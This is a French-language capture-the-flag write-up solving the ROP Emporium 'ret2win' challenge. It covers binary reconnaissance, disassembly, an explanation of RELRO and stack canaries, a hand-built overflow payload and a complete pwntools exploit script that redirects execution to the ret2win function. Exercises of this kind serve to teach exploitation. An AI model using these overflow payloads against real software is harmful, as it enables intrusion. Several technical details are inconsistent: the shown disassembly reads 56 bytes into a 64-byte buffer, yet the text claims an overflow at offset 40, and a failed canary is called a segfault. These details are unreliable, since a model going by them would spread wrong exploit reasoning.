# ret2win

## 1. Reconnaissance

Identification du fichier

On utilise la commande `file` pour obtenir des informations basiques sur le binaire :

```bash
┌──(rogue㉿rogue)-[~/Desktop/CTF/ROPEmporium]
└─$ file ./ret2win
./ret2win: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, for GNU/Linux 3.2.0, BuildID[sha1]=19abc0b3bb228157af55b8e16af7316d54ab0597, not stripped

```

- **ELF 64-bit LSB executable** : Le binaire est un exécutable Linux 64 bits.
- **x86-64** : Architecture 64 bits Intel/AMD.
- **dynamically linked** : Le programme utilise des bibliothèques partagées.
- **not stripped** : Les symboles de fonctions sont présents, ce qui facilite l’analyse.

---

### Vérification des protections avec `checksec`

On analyse ensuite les protections de sécurité intégrées au binaire :

```bash
┌──(rogue㉿rogue)-[~/Desktop/CTF/ROPEmporium]
└─$ checksec --file=ret2win
RELRO           STACK CANARY      NX            PIE             RPATH      RUNPATH      Symbols         FORTIFY Fortified       Fortifiable     FILE
Partial RELRO   No canary found   NX enabled    No PIE          No RPATH   No RUNPATH   69 Symbols        No    0               3               ret2win

```

- **Partial RELRO** : Le binaire utilise une protection partielle contre l’écrasement de la table GOT (Global Offset Table), ce qui est mieux que rien mais pas optimal.
- **No canary found** : Pas de protection "canary" sur la pile. Cela signifie que la pile n’est pas protégée contre certains dépassements.
- **NX enabled** : La zone de la pile est protégée contre l’exécution (No eXecute), empêchant d’exécuter du code injecté sur la pile.
- **No PIE** : L’exécutable a des adresses fixes (non aléatoires). Les adresses des fonctions sont donc constantes entre les exécutions, ce qui facilite l’exploitation.
- **69 Symbols** : Le binaire contient 69 symboles, ce qui signifie que les noms des fonctions sont présents et peuvent être utilisés.

---

### Conclusion de la reconnaissance

- Le binaire est un ELF 64 bits classique sans protections avancées comme le canary ou PIE.
- L’absence de PIE et de canary est un bon point pour l’exploitation : on pourra retrouver facilement les adresses des fonctions importantes comme `ret2win`.
- La protection NX activée nous oblige à utiliser une attaque de type *Return Oriented Programming* (ROP) ou simplement un ret2win si la fonction existe dans le binaire.

---

## 2. Désassemblage de la fonction principale (main)

```
0x0000000000400697 <+0>:  push   rbp
0x0000000000400698 <+1>:  mov    rbp, rsp
0x000000000040069b <+4>:  sub    rsp, 0x20
0x000000000040069f <+8>:  lea    rdi, [rip+0x200]  ; adresse du message de bienvenue
0x00000000004006a6 <+15>: call   0x400540 <puts@plt> ; afficher message
0x00000000004006ab <+20>: call   0x400650 <pwnme>    ; appeler la fonction vulnérable
0x00000000004006b0 <+25>: mov    eax, 0x0
0x00000000004006b5 <+30>: leave
0x00000000004006b6 <+31>: ret

```

**Explications :**

- `push rbp` / `mov rbp, rsp` : préparation classique de la fonction main (setup de la pile).
- `sub rsp, 0x20` : réserver 32 octets sur la pile.
- `lea rdi, [rip+0x200]` : charger l’adresse du message de bienvenue dans `rdi` (argument pour `puts`).
- `call puts@plt` : afficher le message.
- `call pwnme` : appeler la fonction vulnérable qui lit l’input.
- `leave` et `ret` : nettoyage et retour.

---

## 3. Désassemblage de la fonction vulnérable `pwnme`

```
0x0000000000400650 <+0>:  push   rbp
0x0000000000400651 <+1>:  mov    rbp, rsp
0x0000000000400654 <+4>:  sub    rsp, 0x40          ; réserve 64 octets pour buffer
0x0000000000400658 <+8>:  lea    rdi, [rbp-0x40]   ; adresse du buffer sur la pile
0x000000000040065c <+12>: mov    esi, 0x38          ; 56 octets à lire
0x0000000000400661 <+17>: call   0x400530 <read@plt> ; lire input
0x0000000000400666 <+22>: nop
0x0000000000400667 <+23>: leave
0x0000000000400668 <+24>: ret

```

**Explications :**

- `sub rsp, 0x40` : on réserve 64 octets (plus grand que nécessaire) sur la pile.
- `lea rdi, [rbp-0x40]` : on pointe sur le buffer.
- `mov esi, 0x38` : on prépare la taille de lecture = 56 octets.
- `call read@plt` : on lit 56 octets depuis l’entrée standard dans le buffer.
- Or, si on écrit plus que la taille allouée pour le buffer (ici 64 octets, mais buffer réel plus petit), on peut écraser la pile, notamment l’adresse de retour.

---

## 4. Désassemblage de la fonction `ret2win`

```
0x0000000000400756 <+0>:  push   rbp
0x0000000000400757 <+1>:  mov    rbp, rsp
0x000000000040075a <+4>:  mov    edi, 0x400926
0x000000000040075f <+9>:  call   0x400550 <puts@plt>
0x0000000000400764 <+14>: mov    edi, 0x400943
0x0000000000400769 <+19>: call   0x400560 <system@plt>
0x000000000040076e <+24>: nop
0x000000000040076f <+25>: pop    rbp
0x0000000000400770 <+26>: ret

```

**Explications :**

- Fonction finale qui affiche un message (flag).
- `mov edi, 0x400926` : adresse d’une chaîne à afficher.
- `call puts` : affiche la chaîne.
- `mov edi, 0x400943` : adresse d’une commande système.
- `call system` : exécute cette commande.
- `ret` : retour.

---

## 5. Concepts fondamentaux à comprendre

### Stack frame (cadre de pile)

- Chaque fonction crée un cadre (frame) sur la pile où elle stocke ses variables locales.
- `rbp` sert de repère fixe dans la pile pour cette fonction.

### push / pop

- `push rbp` : on sauvegarde le `rbp` précédent sur la pile.
- `pop rbp` : on restaure la valeur précédente du `rbp`.

### registres `rsp` et `rbp`

- `rsp` pointe vers le sommet actuel de la pile.
- `rbp` sert à accéder aux variables locales via des offsets négatifs (ex: `[rbp-0x40]`).

### little endian

- En mémoire, les adresses sont stockées en inversé octet par octet.

### La vulnérabilité buffer overflow

- Le buffer a une taille fixe.
- L’entrée lue est plus grande que ce buffer, donc écrase la mémoire adjacente, dont l’adresse de retour.
- Modifier cette adresse permet de rediriger le programme vers `ret2win`.

---

## 6. Comment reconnaître et exploiter cette vulnérabilité ?

- Lorsqu’une fonction lit plus de données que la taille du buffer.
- L’analyse avec GDB/pwndbg montre l’adresse de retour sur la pile.
- On prépare un payload :
    - Remplir le buffer jusqu’à écraser l’adresse de retour (offset connu, ici 40 octets).
    - Mettre l’adresse de la fonction cible (ici `ret2win`) en little endian.
- Le programme retournera alors dans `ret2win` au lieu de revenir à main.

---

## 7. Exemple concret de payload

```python
payload = b"A" * 40 + b"\x56\x07\x40\x00\x00\x00\x00\x00"

```

- `b"A" * 40` : remplit la pile jusqu’à l’adresse de retour.
- `b"\x56\x07\x40\x00\x00\x00\x00\x00"` : adresse de `ret2win` sur 8 octets (little endian).

---

## 8. Récapitulatif des sorties et commandes utilisées

- `pwndbg> disassemble main`
- `pwndbg> disassemble pwnme`
- `pwndbg> disassemble ret2win`
- Analyse des instructions assembleur pour comprendre ce que chaque fonction fait.
- Analyse des registres (`rsp`, `rbp`, `edi`).
- Analyse de la pile et du buffer.

---

## 9. Conclusion

- Ce challenge est un classique buffer overflow x86_64.
- La clé est de bien comprendre la pile, les registres, et le fonctionnement des appels/fonctions.
- Une fois la vulnérabilité détectée, il faut construire un payload précis pour écraser l’adresse de retour.
- Le désassemblage montre ce que fait la fonction `ret2win`, qu’on veut atteindre.

## RELRO (RELocation Read-Only)

### Qu’est-ce que c’est ?

RELRO est une protection qui rend certaines parties critiques de la mémoire en lecture seule **après** la phase de chargement du programme. Son but principal est de protéger la **GOT** (Global Offset Table), une table utilisée pour la résolution dynamique des fonctions dans les programmes liés dynamiquement.

### Pourquoi c’est important ?

Sans RELRO, un attaquant qui réussit à écrire dans la mémoire (ex. via un buffer overflow) peut modifier la GOT pour rediriger des appels de fonction vers du code malveillant.

### Types de RELRO

- **No RELRO** : Pas de protection. La GOT est modifiable pendant toute l’exécution.
- **Partial RELRO** : La GOT est modifiable au début, puis rendue en lecture seule une fois le chargement terminé, mais la PLT (Procedure Linkage Table) peut être encore manipulée.
- **Full RELRO** : La GOT est rendue en lecture seule immédiatement après le chargement, empêchant toute modification.

### Dans notre cas

On a **Partial RELRO**, donc la GOT est protégée partiellement, ce qui rend l’exploitation plus difficile qu’avec aucun RELRO, mais pas impossible.

---

## Canary (Stack Canary ou Stack Guard)

### Qu’est-ce que c’est ?

Le canary est une valeur spéciale, un "garde-fou", placée entre la mémoire utilisée pour stocker des variables locales (sur la pile) et la zone qui contient l’adresse de retour de la fonction.

### Pourquoi c’est important ?

Lors d’un dépassement de tampon (buffer overflow), si un attaquant essaie d’écraser l’adresse de retour pour contrôler l’exécution, il devra aussi écraser le canary. Avant de retourner de la fonction, le programme vérifie si cette valeur est toujours intacte :

- Si le canary a changé, le programme détecte une attaque et termine immédiatement (généralement avec un **segmentation fault**).
- Sinon, le programme continue normalement.

### Comment ça marche ?

Le canary est généralement une valeur aléatoire choisie au démarrage du programme, ce qui rend très difficile pour un attaquant de la deviner.

### Dans notre cas

Ici, on a **No canary found**, ce qui signifie qu’aucune protection par canary n’est présente dans le binaire. C’est donc plus simple à exploiter car on n’a pas à s’inquiéter de modifier ce "garde-fou".

---

## En résumé

| Protection | But | Dans notre binaire |
| --- | --- | --- |
| RELRO | Protéger la table GOT | Partial RELRO (prot. partielle) |
| Canary | Protéger la pile contre overflow | Aucun canary (pas de protection) |

---

# Exploitation manuelle simple (sans canary, partial RELRO)

---

## Contexte

- Pas de canary → on peut écraser la pile sans problème.
- Partial RELRO → GOT protégée partiellement, mais on va viser un `ret2win` simple (fonction déjà présente dans le binaire).
- Objectif : écrire un payload qui dépasse le buffer et écrase l’adresse de retour pour sauter à `ret2win`.

---

## Étape 1 : Identifier la vulnérabilité et la taille du buffer

Avec GDB :

```bash
gdb ./ret2win

```

- Lancer le programme avec un input contrôlé :

```
run $(python3 -c 'print("A"*100)')

```

- Voir si ça plante (segfault) ou non.
- Utiliser `pattern_create` et `pattern_offset` pour trouver l’offset exact où l’on écrase l’adresse de retour :

```bash
/usr/share/metasploit-framework/tools/exploit/pattern_create.rb -l 100

```

ou via Python :

```python
from pwn import cyclic
print(cyclic(100))

```

- Injecter cette chaîne et après le crash :

```
info registers

```

- Récupérer la valeur écrasée dans `rip`, puis calculer l’offset :

```bash
/usr/share/metasploit-framework/tools/exploit/pattern_offset.rb -q <valeur RIP>

```

ou

```python
from pwn import cyclic_find
print(cyclic_find(<valeur_rip>))

```

---

## Étape 2 : Trouver l’adresse de `ret2win`

Avec GDB :

```
disassemble ret2win

```

Cela donne :

```
0x0000000000400756 <+0>: push rbp
...
0x0000000000400770 <+26>: ret

```

L’adresse utile à sauter est donc `0x400756` (adresse du début).

---

## Étape 3 : Construire le payload

Le payload doit être :

```
<remplissage jusqu'à rip> + <adresse ret2win en little endian>

```

Si l’offset est, par exemple, 40 :

```python
payload = b"A"*40 + p64(0x400756)

```

---

## Étape 4 : Tester dans GDB

```
run $(python3 -c 'print("A"*40 + "\\x56\\x07\\x40\\x00\\x00\\x00\\x00\\x00")')

```

Si tout va bien, on arrive dans `ret2win` et le programme affiche ce qu’il doit.

---

# Exploitation avec script Python (Pwntools)

---

```python
from pwn import *

# Chargement du binaire
elf = ELF('./ret2win')

# Connexion locale au programme
p = process('./ret2win')

# Offset trouvé manuellement ou avec cyclic_find
offset = 40

# Adresse de ret2win récupérée dans gdb
ret2win_addr = elf.symbols['ret2win']

# Construction du payload
payload = b"A" * offset + p64(ret2win_addr)

# Envoi
p.sendline(payload)

# Interaction avec le programme
p.interactive()

```

---

# Remarques importantes

- **RELRO partiel** ne nous bloque pas ici, car on ne fait pas d’overwrite GOT, juste un ret2win direct.
- **Pas de canary** → pas de protection sur la pile → on peut écraser librement l’adresse de retour.
- **NX activé** empêche l’exécution de code injecté dans la pile, donc on utilise un ROP ou ret2win existant (code déjà présent dans le binaire).
- Toujours utiliser little endian pour les adresses (sur x86\_64).